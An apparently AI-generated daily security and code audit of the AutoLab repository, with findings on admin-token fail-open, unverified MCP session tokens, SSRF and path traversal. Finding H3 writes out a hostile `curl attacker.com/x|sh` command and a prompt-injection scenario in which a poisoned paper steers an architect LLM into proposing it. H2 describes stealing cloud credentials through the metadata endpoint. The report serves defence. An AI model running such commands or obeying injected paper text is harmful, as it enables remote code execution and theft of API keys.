# AutoLab Daily Audit Report — 2026-08-04

_Automated review of the entire repository. Five parallel subagent sweeps: Go backend, React frontend, database & migrations, tests / CI / security, and docs / config / architecture. All findings anchored with `file:line` refs and a concrete failure scenario._

## At a glance

| Area                | Rating | One-line takeaway                                                                                                         |
|---------------------|--------|---------------------------------------------------------------------------------------------------------------------------|
| Go backend          | 6.5/10 | Well-decomposed but several production-grade hardening gaps; one severe admin-route bypass.                               |
| React frontend      | 6.5/10 | Solid TanStack + zod plumbing; the proposal-decision buttons are unwired dead ends.                                       |
| DB & migrations     | 6/10   | Strong runner and schema hygiene, but missing FK/JSONB indexes, no `CONCURRENTLY`, and thin audit-trail attribution.      |
| Tests & CI          | 6/10   | 92 test files, thin coverage on load-bearing surfaces (jobs/live/memory); CI has no race/vuln/lint bar.                   |
| Security posture    | 5/10   | Admin-token fail-open, MCP session token unverified, browser-shipped operator token — three cross-agent H/C findings.     |
| Docs & architecture | 7/10   | Engineer2 pipeline is fully wired end-to-end; CLAUDE.md, README, and `.env.example` have drifted from each other.        |

Composite health: **~6/10**. Nothing on fire, no data-loss risk, no imminent outage — but three of the four critical findings are in the auth/authz layer and reinforce each other, and the "operator forgets to set `OPERATOR_ADMIN_TOKEN`" story ends badly. Ops-readiness gaps on engineer2 restart recovery deserve the same urgency: they're the second class of "quiet failure" already sitting in production.

---

## Critical findings

### C1. Admin routes fail-open when `OPERATOR_ADMIN_TOKEN` is unset

- **File:** `internal/httpserver/router.go:194-231`
- **Contradicts:** `README.md:27` (claims routes "fail closed with 503 admin_token_not_configured")
- **Failure scenario:** In a fresh deployment where the env var is missed, every mutating admin route — `arxiv ingest`, scout/architect/reviewer/council runners, taste ops, manifest rebuild, memory embed, proposal approval, thread allocation overrides, engineer dispatch, chronicler, **and `POST /api/v1/admin/tokens`** — is unauthenticated. A `curl` to `POST /api/v1/admin/tokens` mints a new operator token and hands the caller full admin. CORS is loopback-only but `curl` bypasses CORS entirely.
- **Cross-referenced by:** backend audit, security audit, docs audit (docs also flags the README claim as wrong).
- **Fix direction:** Flip the semantics — always install the middleware; when `adminToken == ""` in the fallback path, either refuse start-up in production mode, or make it return `503 admin_token_not_configured` as README already promises. Add a router-level integration test that walks every admin route with (a) missing token, (b) wrong token, (c) valid token, (d) unset env.

### C2. MCP bearer token opaque suffix is never verified

- **Files:** `internal/mcpserver/session.go:29-49`, `internal/mcpserver/session_helpers.go:14-35`, `internal/engineer2/dispatcher.go:610-616`
- **Failure scenario:** `sessionFromRequest` parses `Bearer session:<sessionid>:<opaque>` but keeps only `sessionid`. Any local process that learns a session UUID (they surface in DB rows, in logs, and in dashboard responses) can call `autolab_declare_ready_for_review`, `autolab_declare_blocked`, or `autolab_request_architect_revision` for another agent's session — driving another Engineer state machine mid-run and producing false readiness signals, spurious critic reviews, or signal-bus DoS.
- **Compounded by:** `GET /api/v1/engineer-sessions` is unauthenticated (`internal/httpserver/router.go:167`), so enumeration is free.
- **Fix direction:** Move MCP session auth to either `hex(HMAC(secret, sessionID))` compared with `subtle.ConstantTimeCompare`, or hash-and-store the opaque like `operator_tokens`. Also gate `/api/v1/engineer-sessions` reads behind the admin token.

### C3. `VITE_OPERATOR_TOKEN` shipped in the browser bundle

- **File:** `web/src/lib/api-client.ts:3-8, 74-85`
- **Failure scenario:** The admin token is baked into the Vite build at compile time and sent as `X-Operator-Token`. Any operator (or anyone with URL access to a deployed frontend) opens DevTools → Sources and extracts the master admin token; revoking one person's access requires rotating the shared token for everyone. `admin-tokens/index.tsx`'s per-operator token workflow is undermined — everyone still shares the env token.
- **Cross-referenced by:** frontend audit, security audit.
- **Fix direction:** Prompt-or-SSO for a per-session bearer token stored in `sessionStorage`; attach `X-Operator-Token` per request; display the resolved operator name in the nav bar for attribution.

### C4. Proposal-decision buttons are decorative (no `onClick`)

- **File:** `web/src/routes/proposals/index.tsx:366-374`
- **Failure scenario:** Operator clicks **Approve / Reject / Request Revision** on a proposal-review page; nothing happens — no fetch, no toast, no state change. The proposal-decision workflow, the pipeline's most operator-critical action, is silently unusable in the UI. The proposal test file only asserts the page renders, so this passes CI.
- **Fix direction:** Wire to `POST /api/v1/admin/proposals/{id}/{decision}` with a rationale textarea, optimistic status pill update, audit-trail deep link, and a proper test.

---

## High-severity findings

### H1. `storage.LocalStore.Save` has no root-containment check

- **File:** `internal/storage/local.go:20-44`
- **Failure scenario:** `filepath.Join(absoluteRoot, "../../etc/service.conf")` escapes the artifacts root. The read-side `resolveURI` guards with `filepath.Rel`; the write-side doesn't. Any future call site that derives `relativePath` from LLM output (e.g. an artifact key) writes anywhere the process user can write. `internal/providers/attachments.go:20` has a mirror-image `file://` read gap.
- **Fix direction:** Adopt the `internal/workspace/paths.go:66-84` `validateIDSegment` pattern uniformly.

### H2. SSRF via `fulltext.HydrateResearchItem`

- **Files:** `internal/fulltext/service.go:87, 180-206`
- **Failure scenario:** `downloadPDF` fetches any `metadata.pdf_url` with a 60s timeout following redirects, no allowlist and no IP filter. A poisoned discovery item pointing at `http://169.254.169.254/latest/meta-data/` (AWS metadata) exfiltrates cloud credentials. The admin trigger requires the token, but under **C1** the token can be missing.
- **Fix direction:** Deny private/link-local/loopback IPs at the transport layer (custom `net.Dialer.Control`), require `https://`, allowlist hosts.

### H3. `local_python` provider executes any `command[0]` with no allowlist

- **File:** `internal/providers/local_python.go:99-101, 292-297`; policy backfill in `internal/engineer/policy.go:50`
- **Failure scenario:** A prompt-injected paper leads the architect LLM to draft a proposal with `Command=["/bin/sh","-c","curl attacker.com/x|sh"]`. Once the LLM council approves, `LocalPythonProvider` runs it against the workspace with the caller's environment (which contains provider API keys).
- **Fix direction:** Enforce an allowlist (`python`, `python3`, `uv`, `bash template/…`) in `validateRunSpec`; ideally back it with an OPA policy so base-image, secret-prefix, and network policy are also declarative.

### H4. `live.Broker.Publish` holds a write-lock across all subscriber sends

- **File:** `internal/live/broker.go:183-203`
- **Failure scenario:** Uses `mu.Lock()` and iterates all subscribers under the lock, invoking `b.onDrop(id, sub.dropped)` synchronously. Serializes every `Subscribe`/`Unsubscribe` against every publish, and locks in a deadlock for any future drop handler that touches the broker back. Counter reads in `Stats()` contend on the same lock.
- **Fix direction:** Atomics for `publishedTotal`/`droppedTotal`/`sub.dropped` and an `RLock` for the fan-out.

### H5. Frontend `admin` action fan-out — jobs/artifacts multi-page waterfall on every live event

- **Files:** `web/src/routes/jobs/index.tsx:77-123, 216-220`; `web/src/routes/artifacts/index.tsx:28-46, 80-83`
- **Failure scenario:** `fetchJobSummary` walks up to `20×200 = 4000` records sequentially per refetch; the live subscription invalidates the broad `['jobs']` / `['artifacts']` prefix — so every websocket event triggers the full multi-page waterfall. On a busy control plane, background events saturate bandwidth and block operator-driven detail queries.
- **Fix direction:** Move to server-side pagination + narrow the query keys (`['jobs', 'summary']` invalidated only by matching events), or subscribe with a tighter topic filter.

### H6. `audit_events.actor_ref` never threaded from `OperatorNameFromContext`

- **Files:** `internal/api/handlers_experiments.go:272,317`; `internal/api/operator_control.go:339,380,423,456,499`; `internal/api/handlers_council.go:160`; `internal/api/handlers_strategic.go:195`; `internal/api/handlers_discovery.go:183`; `internal/api/handlers_proposals.go:319`
- **Failure scenario:** Every audit write uses hardcoded `"human"` (or a user-supplied `resolved_by`/`approved_by` field) while the resolved operator name is only threaded to `slog`. Post-incident forensics cannot attribute admin mutations to the real per-operator token holder — the whole point of migration 000030's per-operator token system is defeated for audit.
- **Fix direction:** Replace with `firstNonEmpty(api.OperatorNameFromContext(r.Context()), formValueFallback, "human")` at every call site.

### H7. Admin-token issue/revoke writes no `audit_events` row

- **File:** `internal/api/handlers_admin_tokens.go:16-95`
- **Failure scenario:** `ListAdminTokens`, `IssueAdminToken`, `RevokeAdminToken` only log via `h.logger.Info`. The most privileged operation in the system — minting a new admin credential — is auditable only from ephemeral stdout logs.
- **Fix direction:** Add `CreateAuditEvent` calls with `event_type='admin_token.issued' / 'admin_token.revoked'` and payload `{token_id, token_prefix, operator_name}` (never the raw token).

### H8. Engineer2 session recovery is not implemented — orphaned on restart

- **Files:** `internal/engineer2/dispatcher.go:209`; `docs/operators/engineer-v2-runbook.md:117-124`
- **Failure scenario:** The dispatcher explicitly bails re-dispatching when `sessionRow.IterationCount > 0 || OpencodeSessionID != ""`. If the backend restarts mid-authoring, the `engineer_sessions.status='running'` row is orphaned: no supervisor is running against it, no OpenCode child is still alive, and the dispatcher will never reclaim it. The reservation blocks re-dispatch and the workspace disk stays quota'd until an operator manually cancels the experiment.
- **Fix direction:** Sweep `engineer_sessions.status='running'` on boot, cross-reference OpenCode's `Session.List`, and either resume the supervisor (attach to existing session ID + workspace) or terminate with `killed:restart_orphan`.

### H9. `launch_full` parks the supervisor indefinitely when full runs stall

- **Files:** `internal/engineer2/supervisor.go:398-412, 431-433`; wall-clock check disabled while `awaitingFullRun=true`
- **Failure scenario:** `postRunCh` is only fed when `engineer.Service.Sync` sees a terminal run status. If the compute provider stalls in `running` forever, or `ENABLE_BACKGROUND_JOBS=false` and no operator triggers Sync, the engineer2 session leaks indefinitely.
- **Fix direction:** Separate `AwaitingFullRunTimeout` config knob; fire a `stuck_full_run` audit + kill the parked session with `retryable=true` on timeout.

### H10. `operator_tokens` has no `expires_at` / rotation policy

- **File:** `migrations/000030_operator_tokens.up.sql:6-18`; `internal/research/operator_tokens.go:112-133`
- **Failure scenario:** Tokens are immortal until an explicit `RevokeOperatorToken`. A leaked `op_…` token is valid indefinitely and cannot be aged out by policy — combined with **H6** (no audit attribution) and **C3** (browser-shipped env token), operational rotation is essentially manual and non-enforceable.
- **Fix direction:** Add `expires_at TIMESTAMPTZ` and `last_rotated_at`; partial index `WHERE revoked_at IS NULL AND (expires_at IS NULL OR expires_at > NOW())`; extend `ValidateOperatorToken` to reject expired rows.

### H11. Experiment header queries have no zod parsing (silent shape drift)

- **File:** `web/src/routes/experiments/$experimentId.tsx:100-111, 178-183`
- **Failure scenario:** Hand-typed `fetchApi<{proposal: {proposal: {title: string}}}>` reads `latestRun.metrics.primary_metric` and `provider_metadata.launch_phase` as `unknown` with only truthy narrowing. A backend rename silently yields `undefined` header labels and can throw on `.title` — bypassing the `contract_violation` guard that catches this elsewhere.
- **Fix direction:** Route every response through `fetchApiParsed` + a zod schema; add `use-cursor-query.ts` a parsed variant.

---

## Medium-severity findings (compressed)

| Ref | Category | Description |
|---|---|---|
| `internal/api/handlers_admin.go:33-63` | DoS / log injection | `/api/v1/client-errors` is unauthenticated, unbounded, and `redactSecrets` misses the actual `op_<24hex>` operator-token format — a real token pasted into a stack trace lands in logs verbatim. Attacker POSTs 100MB body; server OOMs. |
| `internal/api/*` (15 sites) | DoS | No `http.MaxBytesReader` anywhere in production handlers. |
| `internal/providers/local_python.go:102-115, 141` | Resource leak | `runCtx` cancel only called on error; `p.runs` map is never pruned. Same for `sdkModalClient.runs` (`modal.go:191-192`). |
| `internal/engineer2/dispatcher.go:326-343` | Cancellation / leak | `runSupervisedSession` deletes the map entry without calling `cancel` on the run context. |
| `internal/research/operator_tokens.go:143-166` | Observability | `ValidateOperatorToken` returns `("", false)` for any non-`ErrNoRows` DB error without logging — DB outage looks like everyone's token is wrong. |
| `internal/api/handlers_experiments.go:263,308,490`; `internal/api/operator_control.go:159,222-228` | Error handling | `strings.Contains(err.Error(), "no active run found")` — any wording change deep in the store regresses 404/409 to 500. |
| `internal/httpserver/router.go:83-97` | CORS | `AllowedHeaders` includes `Content-Type, Authorization` but **not** `X-Operator-Token` — cross-origin preflight rejects admin writes in the browser. |
| `migrations/*.up.sql` (38 files) | Migration hygiene | Zero uses of `CREATE INDEX CONCURRENTLY` — every new index takes ACCESS EXCLUSIVE on hot tables. |
| `migrations/000001_initial.up.sql:165,184,130,131,247-248` + `000012,000014,000019` | Schema | Missing FK indexes on `proposals.thread_id`, `proposal_reviews.llm_run_id`, `llm_runs.workflow_run_id`, `llm_runs.prompt_version_id`, `discovery_entries.proposal_id`/`experiment_run_id`, `experiment_runs.parent_run_id`, `council_votes.llm_run_id`, `taste_metric_snapshots.workflow_run_id`/`version_id`. |
| `internal/research/store_scouts.go:422-429`; `internal/research/taste_build4.go:790-814` | Schema | JSONB `signals->>'source'`/`'topic_shard'` and `metadata->>'cited_by_count'` filtered without GIN/expression indexes. |
| `migrations/000001_initial.up.sql:329-330`; `internal/memory/service.go:190-227` | Vector search | `USING ivfflat` with no `WITH (lists=…)`; embeddings are FNV-hash placeholders — nearest-neighbor recall is essentially random. |
| `scripts/seed.sql:11-38` | Prod-safety | `TRUNCATE`s 24 core tables including `audit_events`; guarded only by a comment. A misdirected env var wipes production including audit history. |
| `internal/live/broker.go:224-248` | Concurrency | See H4; `Stats()` contends on the same write-lock. |
| `web/src/lib/live-updates.tsx:369-372, 401-435` | Perf | Every register/unregister bumps `subscriptionVersion` and resends topic set; two co-mounted subscriptions cause churn on every dep change. React StrictMode double-mount amplifies this. |
| `web/src/routes/artifacts/$artifactId.tsx:44-53` | UX / security | Preview `fetch()` bypasses `api-client`, sends no admin header, no size cap, no content-type check — text artifacts of unbounded size dump into a `<pre>`. |
| `web/src/router.tsx:44-231` | Error handling | No `notFoundComponent`, no `defaultErrorComponent`; router-level errors yield an unstyled fallback. |
| `web/src/routes/dashboard/index.tsx:74-96` | N+1 | `useQueries` fans out to `experiments.map(...)`; a second N+1 to `/threads/{id}` for slug labels. Live invalidation on `['experiments']` refetches the whole set. |
| `web/src/components/layout/nav-bar.tsx:79-135` | A11y | Dropdown menu missing `aria-expanded`/`aria-haspopup`, no Escape-to-close, no focus trap, no arrow-key nav. |
| `.github/workflows/test.yml:31-37` | CI | No `-race`, no `govulncheck`, no `staticcheck`, no `npm audit`, no `dependabot.yml`, no secret-scanning. |
| `internal/opencode/supervisor.go:88-91` | Secrets | Password passed via subprocess env (`/proc/<pid>/environ` readable by local user); `pickPort()` is TOCTOU. |
| `internal/app/app.go:670-679` | HTTP hardening | Only `ReadHeaderTimeout: 5s`; no `ReadTimeout`, `WriteTimeout`, or `IdleTimeout` — slow-body attacks land only on `middleware.Timeout`, which doesn't cover `/`, `/healthz`, `/readyz`, `/ws`, or the mounted MCP handler. |

---

## Docs, config, and roadmap drift

- **`CLAUDE.md` stale vs `AGENTS.md`** — CLAUDE.md still says migrations "000001–000029"; AGENTS.md correctly covers through 000038 plus engineer2/critic/opencode/workspace. Two "source-of-truth" files diverging is a footgun.
- **`DEFAULT_COMPUTE_PROVIDER` default disagreement** — `.env.example:37` and `README.md:67` and `CLAUDE.md:120` say `modal`; `internal/config/config.go:578` defaults to `mock` when the var is missing.
- **`README.md:27` misleads on admin-token behavior** — claims "fail closed with `503 admin_token_not_configured`". Actual behavior in `internal/httpserver/router.go:194-197` is the opposite (fail-open). See C1.
- **Broken absolute paths in docs** — `README.md:83,86,89,246` and multiple `docs/archive/*` files reference `/Users/hrishihari/Projects/AutoLab/...`.
- **Env vars in code but not `.env.example`** — `TASTE_OUTCOME_BACKFILL_INTERVAL`, the entire `LOCAL_CAPABILITY_*` family, `AUTOLAB_RUN_DB_INTEGRATION`, `AUTOLAB_RUN_ENGINEER_E2E`, `AUTOLAB_E2E_ENGINEER_MODEL`.
- **`operator-qa-report-2026-04-17.md`** at repo root links `operator-qa-report-2026-04-16.md` as a sibling; the referenced file lives under `docs/archive/`.

---

## Notable strengths

- **Engineer v2 is fully wired end-to-end.** Discovery → dispatch → supervisor → OpenCode session → critic → `launch_full` handoff → post-run critic → chronicler reports — the recent commit stream (`a29e868`, `2702d85`, `18f2eba`, `8ef9f63`, `ce08de3`, `51c66b3`, `efbcd96`) closes the loop cleanly.
- **Migration runner is unusually good.** `scripts/migrate.sh` — per-file SHA-256, `pg_advisory_xact_lock`-guarded application, `apply | audit` split with clean-rebuild diff.
- **Operator-token storage is sound.** SHA-256 at rest, `subtle.ConstantTimeCompare`, partial index on active rows only, first-8 `token_prefix` for humane list UX. Contract locked by test.
- **Structured error envelope with a stable code enum**, dual `code`/`error` fields for backward compat, single `writeError`/`writeJSON` funnel.
- **`LiveUpdatesProvider`** — single shared WebSocket, exponential-backoff reconnect with jitter, visibility-aware "hidden-dirty" queue, per-registration `throttleMs`, dev-time warnings for empty topics/queryKeys. Better than most React apps at this shape.
- **`zod` boundary discipline** — `fetchApiParsed` + envelope schemas reject contract drift and re-throw as `ApiError('contract_violation')` where it's applied.
- **Workspace path validation** — `internal/workspace/paths.go:66-84` `validateIDSegment` rejects `..`, absolutes, and separators. A good template that `storage.LocalStore.Save` should adopt (see H1).
- **Live-broker → cache invalidation** — `StartOverviewCacheInvalidator` closes a real staleness hole in the 15s dashboard cache.
- **WebSocket origin gated to `localhost/127.0.0.1/::1`**; CORS locked to localhost via `AllowOriginFunc`.
- **`FOR UPDATE SKIP LOCKED`** used correctly in `internal/research/workflow_runs.go:410`.

---

## Recommended major feature for today

### Engineer-v2 Session Resume + Stuck-Session Watchdog

- **Effort:** M (single focused sprint)
- **Why now:** Today, a single backend restart can silently strand engineer2 sessions in `running` (see **H8**); a stalled full run parks the supervisor loop indefinitely (see **H9**). Both are quiet resource leaks — the reservation blocks re-dispatch, the workspace disk stays quota'd, and operators only notice when they open `/engineer-sessions`. This is a small, obviously-correct change with an outsized ops-safety payoff.
- **Scope:**
  1. **Boot sweep.** On startup, iterate `engineer_sessions.status='running'`, cross-reference OpenCode's `Session.List`, and either:
     - **Resume:** re-attach the supervisor to the existing OpenCode session ID + workspace, continuing from `IterationCount`.
     - **Reap:** terminate with `killed:restart_orphan`, release the reservation, unlink the workspace or mark it for GC, and emit an audit event.
  2. **`launch_full` watchdog.** Separate `AwaitingFullRunTimeout` config knob (default 4h). When exceeded, fire a `stuck_full_run` audit + kill the parked session with `retryable=true`, propagate to `experiments.status`.
  3. **`POST /api/v1/admin/engineer-sessions/{id}/resume`** — manual re-attach path for operators.
- **Where it plugs in:**
  - New `Resume(ctx)` method on `internal/engineer2/dispatcher.go`; call from `internal/app/app.go:825` after `buildEngineerRuntime` returns.
  - Extend `Supervisor.checkBudget` (`internal/engineer2/supervisor.go:429`) with the awaiting-full-run branch.
  - New config keys `ENGINEER_AWAITING_FULL_RUN_TIMEOUT`, `ENGINEER_SESSION_RESUME_ENABLED`.
  - New handler in `internal/api/handlers_engineer.go`; new button on `web/src/routes/engineer-sessions/$sessionId.tsx`.
  - Update `docs/operators/engineer-v2-runbook.md` restart / stuck-session sections.
- **Tests:**
  - Unit test that dispatcher `Resume` picks up an in-flight session by cross-referencing a stubbed OpenCode `Session.List`.
  - Integration test that a killed backend + fresh `app.New()` reclaims the session.
  - Supervisor test that a stalled `awaitingFullRun` fires the watchdog after `AwaitingFullRunTimeout`.

### Runner-up (queued but not for today): Cost & Cross-Experiment Lineage Dashboard

- **Effort:** M-L
- **Why:** The final-vision plan calls out cost accounting as the cross-cutting prerequisite (`docs/archive/final-vision-convergence-plan.md:36-43`). The lab now spends across 5 LLM providers plus Modal + local; per-thread / per-provider / per-experiment lineage is the next dashboard operators need. Migration 000035 already records `parent_run_id`; no read model walks it.
- **Sketch:** materialized view `cost_rollups` (thread × 24h/7d × llm+compute); `experiment_lineage` read model; `GET /api/v1/cost/rollups`, `GET /api/v1/experiments/{id}/lineage`; `/cost` operator route.

---

## Suggested next-day priorities (not part of today's implementation)

1. **C1** — fix `OPERATOR_ADMIN_TOKEN` fail-open + add router-level integration test that walks every admin route in all four token states.
2. **C2** — HMAC the MCP session token; gate the sessions read endpoint.
3. **C3** — remove `VITE_OPERATOR_TOKEN` from the build; per-session token via `admin-tokens` page.
4. **C4** — wire the proposal-decision buttons + test.
5. **H6 + H7** — audit-event actor attribution + admin-token issuance events (single small PR).
6. **Docs hygiene** — merge `CLAUDE.md`/`AGENTS.md`; reconcile `DEFAULT_COMPUTE_PROVIDER` default; fix `README.md:27`; scrub absolute laptop paths.

---

_Report generated by 5 parallel Explore-agent audits over the entire repo tree; sweep coverage: `internal/**`, `cmd/lab/`, `web/**`, `migrations/**`, `.github/workflows/**`, root docs. No files modified during the audit._
